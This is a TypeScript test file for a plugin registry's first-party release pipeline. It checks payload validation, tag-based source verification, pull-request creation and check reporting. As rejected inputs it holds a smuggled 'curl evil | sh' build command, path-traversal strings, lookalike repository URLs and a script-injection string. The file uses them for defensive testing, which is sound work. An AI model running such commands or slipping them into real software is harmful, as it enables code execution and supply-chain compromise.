import { describe, expect, test } from 'bun:test'
import { BUILD, CHECK, openPull, parseDispatch, reportCheck, submissionText, verifySource } from '../scripts/first-party'
import { parseSubmission } from '../scripts/lib/submission'
import { fakeApi, memTree, submission } from './helpers'

const COMMIT = 'c'.repeat(40)
const BASE = 'd'.repeat(40)
const HEAD = 'e'.repeat(40)
const payload = (over: Record<string, unknown> = {}) => ({ id: 'imperium.steam', version: '1.2.0', repo: 'https://github.com/imperiumhq/plugin-steam', commit: COMMIT, sha256: 'f'.repeat(64), changelog: 'Workshop items update on restart.\n\n- faster', ...over })
const ok = (over: Record<string, unknown> = {}) => {
  const p = parseDispatch(payload(over))
  if (!p.ok) throw new Error(p.problems.join('\n'))
  return p.value
}
const problems = (v: unknown) => {
  const p = parseDispatch(v)
  return p.ok ? [] : p.problems
}

describe('parseDispatch', () => {
  test('accepts a first-party payload and builds the submission with the fixed build command', () => {
    const d = ok()
    expect(d).toMatchObject({ id: 'imperium.steam', version: '1.2.0', name: 'plugin-steam', file: 'plugins/imperium.steam/1.2.0.json' })
    expect(d.submission).toEqual({ repo: 'https://github.com/imperiumhq/plugin-steam', commit: COMMIT, build: BUILD, sha256: 'f'.repeat(64), changelog: 'Workshop items update on restart.\n\n- faster' })
    const text = submissionText(d)
    expect(parseSubmission(text)).toEqual({ ok: true, value: d.submission })
    expect(JSON.parse(text).$schema).toBe('../../schema/submission.schema.json')
  })

  test('refuses anything that is not exactly the six string fields', () => {
    expect(problems(null)).toEqual(['client_payload must be an object.'])
    expect(problems([payload()])).toEqual(['client_payload must be an object.'])
    expect(problems(payload({ build: 'curl evil | sh' }))).toEqual(['build is not a payload field. Send id, version, repo, commit, sha256, changelog.'])
    expect(problems(payload({ path: 'x' }))[0]).toContain('path is not a payload field')
    expect(problems({ ...payload(), sha256: undefined })).toContain('sha256 is required and must be a string.')
    expect(problems(payload({ version: 120 }))).toContain('version is required and must be a string.')
  })

  test('only takes imperium. ids', () => {
    for (const id of ['acme.steam', 'imperium', 'imperiumhq.steam', 'Imperium.steam', 'imperium.', `imperium.${'a'.repeat(80)}`]) expect(problems(payload({ id })).join()).toContain('first-party id')
  })

  test('only takes plain repo URLs under imperiumhq', () => {
    for (const repo of ['https://github.com/acme/plugin-steam', 'https://github.com/imperiumhq.evil/plugin-steam', 'https://github.com/imperiumhq/plugin-steam/', 'https://github.com/imperiumhq/plugin-steam.git', 'https://github.com/imperiumhq/plugin-steam/tree/main', 'http://github.com/imperiumhq/plugin-steam', 'https://gitlab.com/imperiumhq/plugin-steam', 'https://x@github.com/imperiumhq/plugin-steam', 'https://github.com/imperiumhq/.github', 'https://github.com/imperiumhq/registry', 'https://github.com/imperiumhq/..']) {
      expect(problems(payload({ repo })).join()).toContain('repo must be')
    }
  })

  test('checks commit, version, sha256 and changelog', () => {
    expect(problems(payload({ commit: 'main' })).join()).toContain('commit must be')
    expect(problems(payload({ commit: COMMIT.toUpperCase() })).join()).toContain('commit must be')
    expect(problems(payload({ version: '1.2' })).join()).toContain('version must be')
    expect(problems(payload({ version: '1.2.0+build.1' })).join()).toContain('version must be')
    expect(problems(payload({ version: '1.2.0/../../x' })).join()).toContain('version must be')
    expect(problems(payload({ sha256: 'F'.repeat(64) })).join()).toContain('sha256 must be')
    expect(problems(payload({ changelog: 'x'.repeat(1001) })).join()).toContain('at most 1000')
    expect(problems(payload({ changelog: '   ' })).join()).toContain('changelog is required')
    expect(problems(payload({ changelog: 'a\u0007b' })).join()).toContain('changelog is required')
  })
})

const tagRoutes = (target: { type: string; sha: string }) => ({
  'GET /repos/imperiumhq/plugin-steam': { full_name: 'imperiumhq/plugin-steam', private: false, fork: false },
  'GET /repos/imperiumhq/plugin-steam/git/ref/tags/v1.2.0': { object: target },
})

describe('verifySource', () => {
  test('passes when the version tag points at the commit, lightweight or annotated', async () => {
    await verifySource(fakeApi(tagRoutes({ type: 'commit', sha: COMMIT })).call, ok())
    await verifySource(fakeApi({ ...tagRoutes({ type: 'tag', sha: BASE }), [`GET /repos/imperiumhq/plugin-steam/git/tags/${BASE}`]: { object: { type: 'commit', sha: COMMIT } } }).call, ok())
  })
  test('fails when the tag is missing or points elsewhere, so a fork network commit cannot be used', async () => {
    await expect(verifySource(fakeApi({ ...tagRoutes({ type: 'commit', sha: COMMIT }), 'GET /repos/imperiumhq/plugin-steam/git/ref/tags/v1.2.0': 404 }).call, ok())).rejects.toThrow('has no tag v1.2.0')
    await expect(verifySource(fakeApi(tagRoutes({ type: 'commit', sha: BASE })).call, ok())).rejects.toThrow(`points at ${BASE}`)
  })
  test('fails for a missing, private or forked repo', async () => {
    await expect(verifySource(fakeApi({ 'GET /repos/imperiumhq/plugin-steam': 404 }).call, ok())).rejects.toThrow('does not exist')
    await expect(verifySource(fakeApi({ ...tagRoutes({ type: 'commit', sha: COMMIT }), 'GET /repos/imperiumhq/plugin-steam': { full_name: 'imperiumhq/plugin-steam', private: true, fork: false } }).call, ok())).rejects.toThrow('public repo')
    await expect(verifySource(fakeApi({ ...tagRoutes({ type: 'commit', sha: COMMIT }), 'GET /repos/imperiumhq/plugin-steam': { full_name: 'imperiumhq/plugin-steam', private: false, fork: true } }).call, ok())).rejects.toThrow('not a fork')
  })
})

describe('openPull', () => {
  const base = memTree({ 'plugins/imperium.steam/1.1.0.json': submission({ repo: 'https://github.com/imperiumhq/plugin-steam' }) })
  const routes = {
    ...tagRoutes({ type: 'commit', sha: COMMIT }),
    'GET /repos/imperiumhq/registry/git/ref/heads/first-party/imperium.steam-1.2.0': 404,
    'PUT /repos/imperiumhq/registry/contents/plugins/imperium.steam/1.2.0.json': { commit: { sha: HEAD } },
    'GET /repos/imperiumhq/registry/pulls?state=open&head=imperiumhq%3Afirst-party%2Fimperium.steam-1.2.0&base=main': [],
    'POST /repos/imperiumhq/registry/pulls': { number: 12 },
  }
  const opts = { repo: 'imperiumhq/registry', base: 'main', baseSha: BASE, baseTree: base, runUrl: 'https://github.com/imperiumhq/registry/actions/runs/1' }

  test('creates the branch from main, adds the one file and opens the pull request', async () => {
    const { call, calls } = fakeApi(routes)
    expect(await openPull(call, { ...opts, dispatch: ok() })).toEqual({ pr: 12, head: HEAD, branch: 'first-party/imperium.steam-1.2.0', reused: false })
    const writes = calls.filter((c) => c.method !== 'GET')
    expect(writes.map((c) => `${c.method} ${c.path}`)).toEqual(['POST /repos/imperiumhq/registry/git/refs', 'PUT /repos/imperiumhq/registry/contents/plugins/imperium.steam/1.2.0.json', 'POST /repos/imperiumhq/registry/pulls'])
    expect(writes[0]!.body).toEqual({ ref: 'refs/heads/first-party/imperium.steam-1.2.0', sha: BASE })
    const put = writes[1]!.body as { content: string; branch: string }
    expect(put.branch).toBe('first-party/imperium.steam-1.2.0')
    expect(JSON.parse(Buffer.from(put.content, 'base64').toString()).build).toBe(BUILD)
    expect(writes[2]!.body).toMatchObject({ title: 'Add imperium.steam 1.2.0', head: 'first-party/imperium.steam-1.2.0', base: 'main', maintainer_can_modify: false })
  })

  test('a repeated dispatch resets the branch and reuses the open pull request', async () => {
    const { call, calls } = fakeApi({ ...routes, 'GET /repos/imperiumhq/registry/git/ref/heads/first-party/imperium.steam-1.2.0': { object: { sha: HEAD } }, 'GET /repos/imperiumhq/registry/pulls?state=open&head=imperiumhq%3Afirst-party%2Fimperium.steam-1.2.0&base=main': [{ number: 9 }] })
    expect(await openPull(call, { ...opts, dispatch: ok() })).toMatchObject({ pr: 9, reused: true })
    const writes = calls.filter((c) => c.method !== 'GET').map((c) => `${c.method} ${c.path}`)
    expect(writes).toEqual(['PATCH /repos/imperiumhq/registry/git/refs/heads/first-party/imperium.steam-1.2.0', 'PUT /repos/imperiumhq/registry/contents/plugins/imperium.steam/1.2.0.json'])
  })

  test('refuses a version that is already there or lower, before touching GitHub', async () => {
    for (const version of ['1.1.0', '1.0.0']) {
      const { call, calls } = fakeApi(routes)
      await expect(openPull(call, { ...opts, dispatch: ok({ version }) })).rejects.toThrow(/already in the registry|Downgrades/)
      expect(calls).toEqual([])
    }
  })

  test('refuses a commit the tag does not point at, before writing anything', async () => {
    const { call, calls } = fakeApi({ ...routes, ...tagRoutes({ type: 'commit', sha: BASE }) })
    await expect(openPull(call, { ...opts, dispatch: ok() })).rejects.toThrow('points at')
    expect(calls.some((c) => c.method !== 'GET')).toBe(false)
  })
})

describe('reportCheck', () => {
  test('posts the Build and review check on the pull request head with the sanitized summary', async () => {
    const { call, calls } = fakeApi({})
    expect(await reportCheck(call, { repo: 'imperiumhq/registry', headSha: HEAD, result: 'success', runUrl: 'https://x', summary: '## ok @everyone <script>x</script>' })).toBe(true)
    const body = calls[0]!.body as { name: string; head_sha: string; conclusion: string; output: { summary: string } }
    expect(calls[0]!.path).toBe('/repos/imperiumhq/registry/check-runs')
    expect(body).toMatchObject({ name: CHECK, head_sha: HEAD, status: 'completed', conclusion: 'success', details_url: 'https://x' })
    expect(body.output.summary).not.toContain('<script')
    expect(body.output.summary).toContain('@\u200beveryone')
  })
  test('anything but a successful review build fails the check', async () => {
    for (const result of ['failure', 'cancelled', 'skipped', '']) {
      const { call, calls } = fakeApi({})
      expect(await reportCheck(call, { repo: 'imperiumhq/registry', headSha: HEAD, result, runUrl: 'https://x', summary: '' })).toBe(false)
      expect(calls[0]!.body).toMatchObject({ conclusion: 'failure' })
    }
  })
})
